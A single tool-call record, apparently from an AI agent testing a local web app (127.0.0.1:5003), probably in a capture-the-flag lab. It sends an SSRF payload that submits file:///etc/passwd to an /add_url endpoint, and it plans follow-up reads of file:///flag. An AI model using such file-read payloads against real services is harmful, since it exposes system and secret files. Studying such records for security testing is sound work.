# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察 file:// 输入的保存/拒绝结果；失败则换文件路径变体","directly_call_identifier":"ssrf_file_protocol_passwd","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:5003","body":"url=file%3A%2F%2F%2Fetc%2Fpasswd","concurrent":1,"content-type":"application/x-www-form-urlencoded","delay-seconds":0,"https":"auto","max-body-size":2048,"method":"POST","paths":"/add_url","redirect-times":3,"timeout":10},"next_movements":[{"content":"提交 file:///etc/passwd 验证 file 协议是否被服务端读取","id":"ssrf_file_passwd","op":"add"},{"content":"补充测试 file:///flag 与 file:///flag.txt 并记录结论","id":"ssrf_file_flag","op":"add"}],"server_name":""}
```

